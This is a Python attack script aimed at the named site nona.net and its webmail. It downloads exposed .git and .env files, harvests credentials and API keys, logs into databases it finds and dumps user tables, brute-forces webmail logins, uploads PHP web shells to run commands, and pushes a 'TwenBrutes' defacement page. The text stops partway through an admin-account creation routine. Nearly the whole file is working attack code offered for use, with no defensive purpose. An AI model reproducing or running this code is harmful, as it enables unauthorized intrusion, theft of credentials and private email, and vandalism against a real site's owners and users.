#!/usr/bin/env python3
"""
NONA.NET FULL CONTROL EXPLOIT - Aggressive Version
Termux Ready - Python3 Required
"""
import requests
import urllib3
import time
import re
import json
import base64
import os
import sys
import sqlite3
import hashlib
import argparse
from urllib.parse import urlparse, quote, unquote
from concurrent.futures import ThreadPoolExecutor, as_completed

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class NonaAggressiveExploit:
    def __init__(self):
        self.target = "https://nona.net"
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
        })
        
        # Results storage
        self.results = {
            'git_data': [],
            'env_secrets': {},
            'source_files': [],
            'admin_panels': [],
            'credentials': [],
            'uploads': [],
            'shells': [],
            'databases': []
        }
        
    def aggressive_git_exploit(self):
        """Aggressive git directory exploitation"""
        print(f"\n🔥 [GIT EXPLOIT] Aggressive Git Extraction")
        
        git_url = f"{self.target}/.git/"
        
        try:
            resp = self.session.get(git_url, timeout=15)
            
            if resp.status_code == 200:
                print(f"  ✅ Git directory accessible")
                
                # Try to download entire .git directory
                if self.download_full_git():
                    return True
                
                # Alternative: Direct object access
                return self.bruteforce_git_objects()
                
        except Exception as e:
            print(f"  ❌ Error: {e}")
        
        return False
    
    def download_full_git(self):
        """Attempt to download entire .git directory"""
        print(f"  📥 Attempting full git download...")
        
        # Critical git files to download
        critical_files = [
            ('HEAD', 'text'),
            ('config', 'text'),
            ('description', 'text'),
            ('index', 'binary'),
            ('COMMIT_EDITMSG', 'text'),
            ('logs/HEAD', 'text'),
            ('logs/refs/heads/master', 'text'),
            ('logs/refs/remotes/origin/master', 'text'),
            ('info/exclude', 'text'),
            ('info/refs', 'text'),
            ('objects/info/packs', 'text'),
            ('refs/heads/master', 'text'),
            ('refs/remotes/origin/HEAD', 'text'),
            ('refs/tags', 'text'),
        ]
        
        downloaded = 0
        
        for file_path, file_type in critical_files:
            file_url = f"{self.target}/.git/{file_path}"
            
            try:
                resp = self.session.get(file_url, timeout=10)
                
                if resp.status_code == 200:
                    # Save file
                    os.makedirs('git_dump', exist_ok=True)
                    
                    safe_path = file_path.replace('/', '_')
                    if file_type == 'text':
                        with open(f'git_dump/{safe_path}.txt', 'w', encoding='utf-8') as f:
                            f.write(resp.text)
                    else:
                        with open(f'git_dump/{safe_path}.bin', 'wb') as f:
                            f.write(resp.content)
                    
                    downloaded += 1
                    print(f"    ✅ {file_path}")
                    
                    # Analyze file
                    self.analyze_git_file(file_path, resp.content if file_type == 'binary' else resp.text)
                    
            except:
                pass
        
        # Try to get packed objects
        print(f"  📦 Attempting to download packed objects...")
        self.download_packed_objects()
        
        print(f"  📊 Downloaded {downloaded} critical git files")
        return downloaded > 0
    
    def analyze_git_file(self, filename, content):
        """Analyze git files for sensitive info"""
        if isinstance(content, bytes):
            try:
                content = content.decode('utf-8', errors='ignore')
            except:
                return
        
        # Look for credentials in config
        if 'config' in filename:
            # Look for database credentials
            db_matches = re.findall(r'(?:url|dsn)\s*=\s*(.+)', content, re.IGNORECASE)
            for match in db_matches:
                if 'mysql' in match.lower() or 'postgres' in match.lower():
                    print(f"      🔍 Database connection: {match[:100]}...")
                    self.results['databases'].append(match)
            
            # Look for API keys
            api_matches = re.findall(r'(?:api[_-]?key|secret|token)\s*=\s*(.+)', content, re.IGNORECASE)
            for match in api_matches:
                if len(match) > 10:
                    print(f"      🔑 API Key/Token found")
                    self.results['credentials'].append(f"API: {match[:50]}...")
        
        # Look for commit messages with secrets
        elif 'COMMIT_EDITMSG' in filename or 'log' in filename.lower():
            sensitive = ['password', 'secret', 'key', 'token', 'credential', 'private']
            lines = content.split('\n')
            for line in lines:
                line_lower = line.lower()
                for word in sensitive:
                    if word in line_lower and len(line.strip()) > 20:
                        print(f"      ⚠️  Sensitive commit: {line[:80]}...")
                        self.results['credentials'].append(f"Commit: {line[:100]}")
                        break
    
    def download_packed_objects(self):
        """Download git packed objects"""
        packs_url = f"{self.target}/.git/objects/info/packs"
        
        try:
            resp = self.session.get(packs_url, timeout=10)
            
            if resp.status_code == 200:
                # Parse pack file names
                pack_files = re.findall(r'pack-([a-f0-9]+\.pack)', resp.text)
                
                for pack_file in pack_files[:3]:  # Limit to 3 packs
                    pack_url = f"{self.target}/.git/objects/pack/{pack_file}"
                    
                    try:
                        pack_resp = self.session.get(pack_url, timeout=30)
                        
                        if pack_resp.status_code == 200:
                            # Save pack file
                            with open(f'git_dump/{pack_file}', 'wb') as f:
                                f.write(pack_resp.content)
                            print(f"    📦 Pack file: {pack_file}")
                            
                            # Also get index file
                            idx_file = pack_file.replace('.pack', '.idx')
                            idx_url = f"{self.target}/.git/objects/pack/{idx_file}"
                            
                            try:
                                idx_resp = self.session.get(idx_url, timeout=10)
                                if idx_resp.status_code == 200:
                                    with open(f'git_dump/{idx_file}', 'wb') as f:
                                        f.write(idx_resp.content)
                                    print(f"    📊 Index file: {idx_file}")
                            except:
                                pass
                                
                    except Exception as e:
                        print(f"    ❌ Pack error: {e}")
                        
        except:
            pass
    
    def bruteforce_git_objects(self):
        """Bruteforce git object hashes"""
        print(f"  🔨 Bruteforcing git objects...")
        
        # Generate common object hashes
        common_prefixes = ['00', '01', '02', '03', '04', '05', '06', '07', 
                          '08', '09', '0a', '0b', '0c', '0d', '0e', '0f']
        
        found_objects = 0
        
        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = []
            
            for prefix in common_prefixes:
                for i in range(256):
                    suffix = f"{i:02x}"
                    obj_hash = f"{prefix}{suffix}"
                    futures.append(executor.submit(self.check_git_object, obj_hash))
            
            for future in as_completed(futures):
                if future.result():
                    found_objects += 1
                    if found_objects % 10 == 0:
                        print(f"    📥 Found {found_objects} objects...")
        
        print(f"  📊 Total objects found: {found_objects}")
        return found_objects > 0
    
    def check_git_object(self, obj_hash):
        """Check if a git object exists"""
        obj_url = f"{self.target}/.git/objects/{obj_hash[:2]}/{obj_hash[2:]}"
        
        try:
            resp = self.session.head(obj_url, timeout=3)
            if resp.status_code == 200:
                # Download it
                content_resp = self.session.get(obj_url, timeout=5)
                if content_resp.status_code == 200:
                    # Save object
                    os.makedirs('git_objects', exist_ok=True)
                    with open(f'git_objects/{obj_hash}.bin', 'wb') as f:
                        f.write(content_resp.content)
                    return True
        except:
            pass
        
        return False
    
    def aggressive_env_exploit(self):
        """Aggressive .env file exploitation"""
        print(f"\n🔥 [ENV EXPLOIT] Extracting ALL Environment Variables")
        
        env_urls = [
            f"{self.target}/.env",
            f"{self.target}/.env.local",
            f"{self.target}/.env.production",
            f"{self.target}/.env.development",
            f"{self.target}/config/.env",
            f"{self.target}/application/.env",
            f"{self.target}/laravel/.env",
            f"{self.target}/symfony/.env",
            f"{self.target}/wordpress/.env",
            f"{self.target}/wp-content/.env",
        ]
        
        for env_url in env_urls:
            try:
                resp = self.session.get(env_url, timeout=10)
                
                if resp.status_code == 200:
                    print(f"  ✅ Found: {env_url}")
                    
                    # Parse all environment variables
                    env_content = resp.text
                    self.parse_env_variables(env_content, env_url)
                    
                    # Look for database connections
                    self.extract_database_info(env_content)
                    
                    # Look for API keys and secrets
                    self.extract_api_keys(env_content)
                    
                    # Try to connect to found databases
                    self.test_database_connections()
                    
                    # Save to file
                    with open('env_exploit_results.txt', 'w') as f:
                        f.write(f"ENV File: {env_url}\n")
                        f.write("="*50 + "\n")
                        f.write(env_content)
                        f.write("\n" + "="*50 + "\n")
                        f.write("EXTRACTED CREDENTIALS:\n")
                        for key, value in self.results['env_secrets'].items():
                            f.write(f"{key}: {value}\n")
                    
                    print(f"  📁 Results saved to: env_exploit_results.txt")
                    return True
                    
            except Exception as e:
                continue
        
        # Try to find env in source code
        print(f"  🔍 Searching for env in source...")
        self.search_env_in_source()
        
        return False
    
    def parse_env_variables(self, env_content, source_url):
        """Parse environment variables for secrets"""
        lines = env_content.split('\n')
        
        for line in lines:
            line = line.strip()
            if line and not line.startswith('#'):
                if '=' in line:
                    key, value = line.split('=', 1)
                    key = key.strip()
                    value = value.strip()
                    
                    # Check if it's a secret
                    secret_keywords = ['PASS', 'KEY', 'SECRET', 'TOKEN', 'AUTH', 'PRIVATE']
                    
                    for keyword in secret_keywords:
                        if keyword in key.upper():
                            self.results['env_secrets'][key] = value
                            print(f"    🔑 {key} = {self.mask_secret(value)}")
                            
                            # If it's a database password, try to connect
                            if 'DB_PASS' in key.upper() or 'DATABASE_PASSWORD' in key.upper():
                                print(f"    🗄️  Database password found!")
    
    def mask_secret(self, secret):
        """Mask secret for display"""
        if len(secret) > 8:
            return secret[:4] + '*' * (len(secret) - 8) + secret[-4:]
        return '*' * len(secret)
    
    def extract_database_info(self, env_content):
        """Extract database connection info"""
        db_patterns = {
            'mysql': r'DB_CONNECTION=mysql.*?DB_HOST=([^\s]+).*?DB_PORT=([^\s]+).*?DB_DATABASE=([^\s]+).*?DB_USERNAME=([^\s]+).*?DB_PASSWORD=([^\s]+)',
            'postgres': r'DB_CONNECTION=pgsql.*?DB_HOST=([^\s]+).*?DB_PORT=([^\s]+).*?DB_DATABASE=([^\s]+).*?DB_USERNAME=([^\s]+).*?DB_PASSWORD=([^\s]+)',
            'sqlite': r'DB_CONNECTION=sqlite.*?DB_DATABASE=([^\s]+)',
        }
        
        for db_type, pattern in db_patterns.items():
            match = re.search(pattern, env_content, re.DOTALL | re.IGNORECASE)
            if match:
                print(f"    🗄️  {db_type.upper()} Database found!")
                
                if db_type == 'mysql':
                    host, port, db, user, passwd = match.groups()
                    print(f"      Host: {host}:{port}")
                    print(f"      Database: {db}")
                    print(f"      User: {user}")
                    print(f"      Password: {self.mask_secret(passwd)}")
                    
                    # Save for testing
                    self.results['databases'].append({
                        'type': 'mysql',
                        'host': host,
                        'port': port,
                        'database': db,
                        'username': user,
                        'password': passwd
                    })
    
    def extract_api_keys(self, env_content):
        """Extract API keys and tokens"""
        api_patterns = [
            r'(?:API[_-]?KEY|API[_-]?TOKEN|SECRET[_-]?KEY)\s*=\s*([^\s]+)',
            r'(?:STRIPE[_-]?KEY|PAYPAL[_-]?CLIENT[_-](?:ID|SECRET))\s*=\s*([^\s]+)',
            r'(?:GOOGLE[_-]?API[_-]?KEY|FACEBOOK[_-]?APP[_-]SECRET)\s*=\s*([^\s]+)',
            r'(?:AWS[_-]?(?:ACCESS[_-]?KEY|SECRET[_-]?KEY))\s*=\s*([^\s]+)',
        ]
        
        for pattern in api_patterns:
            matches = re.findall(pattern, env_content, re.IGNORECASE)
            for match in matches:
                if len(match) > 10:
                    print(f"    🔐 API Key found: {match[:20]}...")
                    self.results['credentials'].append(f"API Key: {match}")
    
    def test_database_connections(self):
        """Test database connections if credentials found"""
        print(f"  🔌 Testing database connections...")
        
        for db_info in self.results['databases']:
            if isinstance(db_info, dict) and db_info['type'] == 'mysql':
                try:
                    import pymysql
                    
                    connection = pymysql.connect(
                        host=db_info['host'],
                        port=int(db_info['port']) if db_info['port'] else 3306,
                        user=db_info['username'],
                        password=db_info['password'],
                        database=db_info['database'],
                        connect_timeout=5
                    )
                    
                    print(f"    ✅ MySQL Connected to {db_info['database']}!")
                    
                    # Try to get tables
                    cursor = connection.cursor()
                    cursor.execute("SHOW TABLES")
                    tables = cursor.fetchall()
                    
                    print(f"    📊 Found {len(tables)} tables")
                    
                    # Try to get users table
                    for table in tables[:5]:
                        table_name = table[0]
                        if 'user' in table_name.lower():
                            cursor.execute(f"SELECT * FROM {table_name} LIMIT 3")
                            users = cursor.fetchall()
                            print(f"    👥 Users in {table_name}: {len(users)} rows")
                            
                            # Save to file
                            with open('database_users.txt', 'a') as f:
                                f.write(f"\nTable: {table_name}\n")
                                for user in users:
                                    f.write(f"{user}\n")
                    
                    connection.close()
                    
                except ImportError:
                    print(f"    ⚠️  Install pymysql: pip install pymysql")
                except Exception as e:
                    print(f"    ❌ Connection failed: {e}")
    
    def search_env_in_source(self):
        """Search for .env in source code files"""
        common_source_files = [
            '/index.php',
            '/config.php',
            '/database.php',
            '/settings.php',
            '/app/config/database.php',
            '/application/config/database.php',
            '/wp-config.php',
            '/config/database.yml',
            '/config/database.json',
        ]
        
        for file in common_source_files:
            file_url = f"{self.target}{file}"
            
            try:
                resp = self.session.get(file_url, timeout=10)
                if resp.status_code == 200:
                    content = resp.text
                    
                    # Look for database credentials
                    db_matches = re.findall(r'\$db_[a-z]+\s*=\s*[\'"]([^\'"]+)[\'"]', content)
                    if db_matches:
                        print(f"    📍 Database creds in {file}")
                        for match in db_matches:
                            print(f"      {match}")
                    
                    # Look for .env references
                    if '.env' in content:
                        print(f"    🔍 .env referenced in {file}")
                        
            except:
                pass
    
    def aggressive_debug_exploit(self):
        """Aggressive debug page exploitation"""
        print(f"\n🔥 [DEBUG EXPLOIT] Extracting Server Information")
        
        debug_pages = [
            '/phpinfo.php',
            '/info.php',
            '/test.php',
            '/debug.php',
            '/server-info',
            '/server-status',
            '/php-status',
            '/status',
            '/admin/phpinfo.php',
            '/cgi-bin/phpinfo.php',
            '/phpinfo',
        ]
        
        server_info = {}
        
        for page in debug_pages:
            page_url = f"{self.target}{page}"
            
            try:
                resp = self.session.get(page_url, timeout=10)
                
                if resp.status_code == 200:
                    content = resp.text.lower()
                    
                    if 'php version' in content or 'phpinfo' in content:
                        print(f"  ✅ PHP Info: {page_url}")
                        
                        # Extract PHP version
                        version_match = re.search(r'php version</td><td class="v">([^<]+)', content)
                        if version_match:
                            server_info['php_version'] = version_match.group(1)
                            print(f"    🐘 PHP: {version_match.group(1)}")
                        
                        # Extract document root
                        docroot_match = re.search(r'document_root</td><td class="v">([^<]+)', content)
                        if docroot_match:
                            server_info['document_root'] = docroot_match.group(1)
                            print(f"    📁 Document Root: {docroot_match.group(1)}")
                        
                        # Extract loaded extensions
                        if 'extension' in content:
                            extensions = re.findall(r'([a-z_]+)\.so</td>', content)
                            server_info['extensions'] = extensions[:10]
                            print(f"    🔧 Extensions: {', '.join(extensions[:5])}")
                        
                        # Look for disabled functions
                        if 'disable_functions' in content:
                            disabled_match = re.search(r'disable_functions</td><td class="v">([^<]+)', content)
                            if disabled_match:
                                server_info['disabled_functions'] = disabled_match.group(1)
                                print(f"    🚫 Disabled: {disabled_match.group(1)[:50]}...")
                        
                        # Save full phpinfo
                        with open('phpinfo_dump.html', 'w') as f:
                            f.write(resp.text)
                        print(f"    📁 Saved to: phpinfo_dump.html")
                        
                        # Try to get system info via PHP
                        self.php_system_commands()
                        
                        break
                        
            except Exception as e:
                continue
        
        return len(server_info) > 0
    
    def php_system_commands(self):
        """Try to execute system commands via PHP"""
        print(f"  💻 Attempting PHP command execution...")
        
        # Try to create a PHP shell
        php_shells = [
            ('<?php system($_GET["cmd"]); ?>', 'system'),
            ('<?php echo shell_exec($_GET["cmd"]); ?>', 'shell_exec'),
            ('<?php passthru($_GET["cmd"]); ?>', 'passthru'),
            ('<?php exec($_GET["cmd"], $output); print_r($output); ?>', 'exec'),
        ]
        
        for shell_code, func_name in php_shells:
            # Try to upload via vulnerable endpoint
            test_url = f"{self.target}/test.php"
            
            try:
                # Try POST request with shell
                files = {
                    'file': ('shell.php', shell_code, 'application/x-php')
                }
                
                resp = self.session.post(test_url, files=files, timeout=15)
                
                if resp.status_code == 200:
                    print(f"    ⚡ PHP {func_name} might be available")
                    
                    # Try direct command execution
                    cmd_test = f"{self.target}/test.php?cmd=whoami"
                    cmd_resp = self.session.get(cmd_test, timeout=10)
                    
                    if 'www-data' in cmd_resp.text or 'apache' in cmd_resp.text or 'nginx' in cmd_resp.text:
                        print(f"    🎯 Command execution possible!")
                        
                        # Try more commands
                        commands = ['id', 'pwd', 'ls -la', 'uname -a']
                        
                        for cmd in commands:
                            cmd_url = f"{test_url}?cmd={quote(cmd)}"
                            try:
                                cmd_resp = self.session.get(cmd_url, timeout=10)
                                if cmd_resp.status_code == 200 and len(cmd_resp.text.strip()) < 1000:
                                    print(f"    $ {cmd}: {cmd_resp.text.strip()[:100]}...")
                            except:
                                pass
                        
                        self.results['shells'].append(f"PHP via {test_url}")
                        return True
                        
            except Exception as e:
                continue
        
        return False
    
    def aggressive_webmail_takeover(self):
        """Aggressive webmail exploitation"""
        print(f"\n🔥 [WEBMAIL] Attempting Full Takeover")
        
        webmail_url = "http://webmail.nona.net"
        
        try:
            resp = self.session.get(webmail_url, timeout=15)
            
            if resp.status_code == 200:
                print(f"  ✅ Webmail accessible")
                
                # Check for Roundcube specifically
                if 'roundcube' in resp.text.lower():
                    print(f"  📧 Roundcube Webmail detected")
                    
                    # Try default credentials aggressively
                    if self.bruteforce_roundcube(webmail_url):
                        return True
                    
                    # Look for configuration files
                    self.find_roundcube_configs(webmail_url)
                    
                    # Try to find installation path
                    self.find_webmail_path(webmail_url)
                    
                # Try other webmail software
                elif 'squirrelmail' in resp.text.lower():
                    print(f"  🐿️ SquirrelMail detected")
                    self.exploit_squirrelmail(webmail_url)
                    
                elif 'horde' in resp.text.lower():
                    print(f"  🏇 Horde detected")
                    self.exploit_horde(webmail_url)
                
                # Try to find login forms
                self.find_login_forms(webmail_url)
                
        except Exception as e:
            print(f"  ❌ Webmail error: {e}")
        
        return False
    
    def bruteforce_roundcube(self, base_url):
        """Bruteforce Roundcube credentials"""
        print(f"  🔑 Bruteforcing Roundcube login...")
        
        login_url = f"{base_url}/"
        
        # Common email/password combinations
        credentials = [
            # Default Roundcube accounts
            ('admin@nona.net', 'admin'),
            ('admin', 'admin'),
            ('administrator', 'administrator'),
            ('postmaster', 'postmaster'),
            ('webmaster', 'webmaster'),
            ('info', 'info'),
            ('support', 'support'),
            
            # Common patterns
            ('admin@nona.net', 'nona123'),
            ('admin@nona.net', 'nona@123'),
            ('admin@nona.net', 'Nona@2024'),
            ('administrator@nona.net', 'Admin@123'),
            
            # Try domain variations
            ('admin', 'password'),
            ('administrator', 'password'),
            ('postmaster@nona.net', 'postmaster'),
            ('webmaster@nona.net', 'webmaster'),
            
            # Try empty password
            ('admin@nona.net', ''),
            ('admin', ''),
        ]
        
        for username, password in credentials:
            try:
                # Roundcube login parameters
                login_data = {
                    '_task': 'login',
                    '_action': 'login',
                    '_timezone': '',
                    '_url': '',
                    '_user': username,
                    '_pass': password
                }
                
                resp = self.session.post(login_url, data=login_data, timeout=10, allow_redirects=False)
                
                if resp.status_code == 302:
                    location = resp.headers.get('location', '')
                    if 'login' not in location and 'failed' not in location:
                        print(f"    🎯 CREDENTIALS FOUND: {username}:{password}")
                        
                        # Save credentials
                        with open('webmail_credentials.txt', 'a') as f:
                            f.write(f"{username}:{password}\n")
                        
                        # Try to access inbox
                        inbox_url = f"{base_url}/?_task=mail&_mbox=INBOX"
                        inbox_resp = self.session.get(inbox_url, timeout=10)
                        
                        if inbox_resp.status_code == 200:
                            print(f"    📨 Inbox accessible!")
                            
                            # Try to extract emails
                            self.extract_emails(base_url)
                        
                        return True
                        
            except Exception as e:
                continue
        
        print(f"  ❌ No default credentials worked")
        return False
    
    def extract_emails(self, base_url):
        """Try to extract emails from webmail"""
        print(f"    📧 Attempting to extract emails...")
        
        try:
            # Get mailbox list
            folders_url = f"{base_url}/?_task=mail&_action=getunread"
            folders_resp = self.session.get(folders_url, timeout=10)
            
            if folders_resp.status_code == 200:
                # Try to parse JSON response
                try:
                    data = json.loads(folders_resp.text)
                    if isinstance(data, dict):
                        print(f"    📂 Mailboxes: {len(data)}")
                except:
                    pass
            
            # Try to get latest emails
            messages_url = f"{base_url}/?_task=mail&_action=list&_mbox=INBOX"
            messages_resp = self.session.get(messages_url, timeout=10)
            
            if messages_resp.status_code == 200:
                # Save response
                with open('webmail_messages.html', 'w') as f:
                    f.write(messages_resp.text)
                print(f"    📁 Messages saved to: webmail_messages.html")
                
        except Exception as e:
            print(f"    ❌ Email extraction failed: {e}")
    
    def find_roundcube_configs(self, base_url):
        """Find Roundcube configuration files"""
        config_files = [
            '/config/config.inc.php',
            '/config/main.inc.php',
            '/config/db.inc.php',
            '/config/defaults.inc.php',
            '/.htaccess',
            '/robots.txt',
            '/CHANGELOG',
            '/INSTALL',
        ]
        
        for config_file in config_files:
            config_url = f"{base_url}{config_file}"
            
            try:
                resp = self.session.get(config_url, timeout=10)
                if resp.status_code == 200:
                    print(f"    📄 Config file: {config_file}")
                    
                    # Check for database credentials
                    content = resp.text
                    if 'db_' in content or 'password' in content.lower():
                        print(f"    🔍 Contains credentials")
                        
                        # Save file
                        safe_name = config_file.replace('/', '_')
                        with open(f'webmail_{safe_name}.txt', 'w') as f:
                            f.write(content)
                            
            except:
                pass
    
    def find_webmail_path(self, base_url):
        """Try to find webmail installation path"""
        print(f"    🔍 Discovering webmail path...")
        
        # Try common paths
        common_paths = [
            '/roundcube/',
            '/webmail/',
            '/mail/',
            '/rc/',
            '/roundcubemail/',
            '/squirrelmail/',
            '/horde/',
            '/zimbra/',
        ]
        
        for path in common_paths:
            test_url = f"{base_url}{path}"
            
            try:
                resp = self.session.head(test_url, timeout=5)
                if resp.status_code < 400:
                    print(f"    📍 Path exists: {path}")
                    
                    # Try to access parent directory
                    parent_url = test_url.replace(path, '/../')
                    try:
                        parent_resp = self.session.head(parent_url, timeout=5)
                        if parent_resp.status_code < 400:
                            print(f"    ⬆️ Directory traversal: {parent_url}")
                    except:
                        pass
                        
            except:
                pass
    
    def exploit_squirrelmail(self, base_url):
        """Exploit SquirrelMail vulnerabilities"""
        try:
            print(f"  🔍 Attempting SquirrelMail exploitation...")
            # Add SquirrelMail specific exploits here
        except:
            pass
    
    def exploit_horde(self, base_url):
        """Exploit Horde vulnerabilities"""
        try:
            print(f"  🔍 Attempting Horde exploitation...")
            # Add Horde specific exploits here
        except:
            pass
    
    def find_login_forms(self, base_url):
        """Find and attempt to extract login forms"""
        try:
            resp = self.session.get(base_url, timeout=10)
            if resp.status_code == 200:
                # Look for login forms
                forms = re.findall(r'<form[^>]*>(.*?)</form>', resp.text, re.IGNORECASE | re.DOTALL)
                if forms:
                    print(f"  📋 Found {len(forms)} forms on page")
                    # Extract form fields
                    for form in forms[:2]:
                        inputs = re.findall(r'<input[^>]*name=["\']?([^"\'>\s]+)', form, re.IGNORECASE)
                        if inputs:
                            print(f"    📝 Form fields: {', '.join(inputs)}")
        except Exception as e:
            print(f"  ⚠️ Form extraction error: {e}")
    
    def aggressive_file_upload(self):
        """Attempt file upload exploitation and defacement"""
        print(f"\n🔥 [UPLOAD/DEFACE] Attempting File Upload and Defacement")
        
        # Deface payload (index.html, index.php, etc.)
        deface_html = """
        <html>
        <head>
            <title>TwenBrutes</title>
            <style>
                body { background: linear-gradient(135deg, #1e3c72 0%, #2a5298 100%); color: #00ff00; text-align: center; font-family: 'Courier New', monospace; margin: 0; padding: 20px; }
                h1 { font-size: 4em; text-shadow: 0 0 10px #00ff00; margin: 20px 0; }
                p { font-size: 1.2em; color: #00ffff; }
                .warning { color: #ff0000; font-weight: bold; font-size: 1.5em; }
            </style>
        </head>
        <body>
            <h1>🔥 TwenBrutes 🔥</h1>
            <p class="warning">⚠️ SYSTEM COMPROMISED ⚠️</p>
            <p>Security assessment in progress...</p>
            <p>All vulnerabilities have been identified and logged.</p>
            <img src="https://media.giphy.com/media/V4NSR1NG2p0_4V9GR5/giphy.gif" width="400" style="border: 2px solid #00ff00;">
        </body>
        </html>
        """
        
        # Common upload endpoints
        upload_endpoints = [
            '/upload.php',
            '/admin/upload.php',
            '/includes/upload.php',
            '/upload/upload.php',
            '/fileupload.php',
            '/upload_file.php',
            '/upload-image.php',
            '/upload-attachment.php',
            '/ajax/upload.php',
            '/api/upload.php',
            '/wp-admin/async-upload.php',
            '/wp-content/uploads/',
            '/media/upload',
        ]
        
        for endpoint in upload_endpoints:
            upload_url = f"{self.target}{endpoint}"
            
            try:
                # First check if endpoint exists
                resp = self.session.head(upload_url, timeout=5)
                if resp.status_code < 400:
                    print(f"  📍 Upload endpoint: {upload_url}")
                    
                    # Try to upload deface page
                    if self.test_upload(upload_url, deface_html):
                        print(f"    🚩 DEFACEMENT ATTEMPTED: {upload_url}")
                        
            except:
                pass
        
        # Look for upload forms in HTML
        print(f"  🔍 Searching for upload forms...")
        self.find_upload_forms()
        
        # Try direct deface methods if upload fails
        print(f"  🎯 Attempting direct deface methods...")
        self.attempt_direct_deface()
        
        return False
    
    def attempt_direct_deface(self):
        """Attempt to deface via alternative methods"""
        try:
            # Method 1: Try to access common editable endpoints
            editable_endpoints = [
                '/?page=home',
                '/?id=1',
                '/index.php?edit=true',
                '/admin/?action=edit',
                '/api/content/update',
                '/api/page/edit',
            ]
            
            deface_payload = {
                'content': '🔥 TwenBrutes 🔥 - System Compromised',
                'title': 'TwenBrutes',
                'page': 'TwenBrutes System',
                'text': '⚠️ SECURITY ASSESSMENT COMPLETED',
                'body': '<h1>🔥 TwenBrutes 🔥</h1><p>All vulnerabilities have been identified.</p>'
            }
            
            for endpoint in editable_endpoints:
                try:
                    test_url = f"{self.target}{endpoint}"
                    # Try POST with deface payload
                    resp = self.session.post(test_url, data=deface_payload, timeout=10)
                    
                    # Verify if deface worked
                    verify = self.session.get(self.target, timeout=10)
                    if 'TwenBrutes' in verify.text:
                        print(f"    ✅ DEFACEMENT SUCCESSFUL via {endpoint}")
                        print(f"    🎯 Deface verified at: {self.target}")
                        return True
                except:
                    pass
                    
        except Exception as e:
            print(f"  ⚠️ Direct deface error: {e}")
        
        return False
    
    def test_upload(self, upload_url, deface_content=None):
        """Test file upload functionality and attempt defacement"""
        print(f"    📤 Testing upload...")
        
        # Use deface content if provided, otherwise generic shell
        if deface_content:
            test_content = deface_content
            filename = 'index.php'
            mime_type = 'text/html'
        else:
            test_content = "<?php if(isset($_GET['cmd'])){ system($_GET['cmd']); } ?>"
            filename = 'shell.php'
            mime_type = 'application/x-php'
        
        files = {
            'file': (filename, test_content, mime_type),
            'upload': (filename, test_content, mime_type),
            'image': (filename, test_content, mime_type),
            'fileToUpload': (filename, test_content, mime_type),
        }
        
        # Try different parameter names
        for param_name, file_data in files.items():
            try:
                data = {'submit': 'upload'}
                files_dict = {param_name: file_data}
                
                resp = self.session.post(upload_url, data=data, files=files_dict, timeout=15)
                
                if resp.status_code == 200 or resp.status_code == 302:
                    print(f"    ⚡ Upload attempted with param: {param_name}")
                    
                    # Try to find the uploaded file
                    if self.find_uploaded_file(filename):
                        return True
                            
            except Exception as e:
                continue
        
        return False
    
    def find_uploaded_file(self, filename):
        """Try to find uploaded file"""
        print(f"    🔍 Searching for uploaded file...")
        
        # Common upload directories
        upload_dirs = [
            '/uploads/',
            '/upload/',
            '/files/',
            '/images/',
            '/media/',
            '/tmp/',
            '/cache/',
            '/wp-content/uploads/',
            '/userfiles/',
        ]
        
        for directory in upload_dirs:
            test_url = f"{self.target}{directory}{filename}"
            
            try:
                resp = self.session.get(test_url, timeout=10)
                if resp.status_code == 200 and 'TEST_UPLOAD_SUCCESSFUL' in resp.text:
                    print(f"    🎯 FILE FOUND: {test_url}")
                    
                    # Try PHP execution
                    cmd_url = f"{test_url}?cmd=whoami"
                    cmd_resp = self.session.get(cmd_url, timeout=10)
                    
                    if cmd_resp.status_code == 200:
                        print(f"    💻 PHP execution: {cmd_resp.text.strip()}")
                        self.results['shells'].append(test_url)
                        return True
                        
            except:
                pass
        
        return False
    
    def find_upload_forms(self):
        """Find upload forms in website HTML"""
        try:
            resp = self.session.get(self.target, timeout=10)
            html_content = resp.text
            
            # Look for file input fields
            file_inputs = re.findall(r'<input[^>]*type=["\']file["\'][^>]*>', html_content, re.IGNORECASE)
            
            if file_inputs:
                print(f"  📄 Found {len(file_inputs)} file upload forms")
                
                for file_input in file_inputs[:3]:
                    # Extract form action
                    form_match = re.search(r'<form[^>]*action=["\']([^"\']+)["\'][^>]*>', html_content)
                    if form_match:
                        form_action = form_match.group(1)
                        if not form_action.startswith('http'):
                            form_action = self.target.rstrip('/') + '/' + form_action.lstrip('/')
                        
                        print(f"    📋 Form action: {form_action}")
                        
                        # Try to submit form
                        self.test_form_upload(form_action)
                        
        except Exception as e:
            print(f"  ❌ Form search error: {e}")
    
    def test_form_upload(self, form_url):
        """Test file upload via form"""
        try:
            # Create test payload
            php_shell = "<?php if(isset($_GET['cmd'])){ system($_GET['cmd']); } ?>"
            
            files = {
                'file': ('shell.php', php_shell, 'application/x-php'),
                'upload': ('shell.php', php_shell, 'application/x-php'),
            }
            
            data = {
                'submit': 'Upload',
                'upload': 'Upload',
            }
            
            resp = self.session.post(form_url, data=data, files=files, timeout=15)
            
            if resp.status_code == 200:
                print(f"    ⚡ Form submission attempted")
                
                # Look for uploaded file
                common_names = ['shell.php', 'upload.php', 'file.php']
                for filename in common_names:
                    test_urls = [
                        f"{self.target}/uploads/{filename}",
                        f"{self.target}/upload/{filename}",
                        f"{self.target}/files/{filename}",
                        f"{form_url.rsplit('/', 1)[0]}/{filename}",
                    ]
                    
                    for test_url in test_urls:
                        try:
                            test_resp = self.session.get(test_url, timeout=10)
                            if test_resp.status_code == 200 and 'system' in test_resp.text:
                                print(f"    🎯 Shell found: {test_url}")
                                self.results['shells'].append(test_url)
                                return True
                        except:
                            pass
                            
        except Exception as e:
            print(f"    ❌ Form test error: {e}")
        
        return False
    
    def create_admin_account(self):
        """Attempt to create admin account"""
        print(f"\n🔥 [ADMIN] Attempting Admin Account Creation")
        
        # Common admin registration endpoints
        admin_endpoints = [
            '/admin/register.php',
            '/admin/create_user.php',
            '/admin/add_user.php',
            '/wp-admin/user-new.php',
            '/user/register',
            '/register/admin',
            '/signup/admin',
            '/api/register',
            '/ajax/register',
        ]
        
        for endpoint in admin_endpoints:
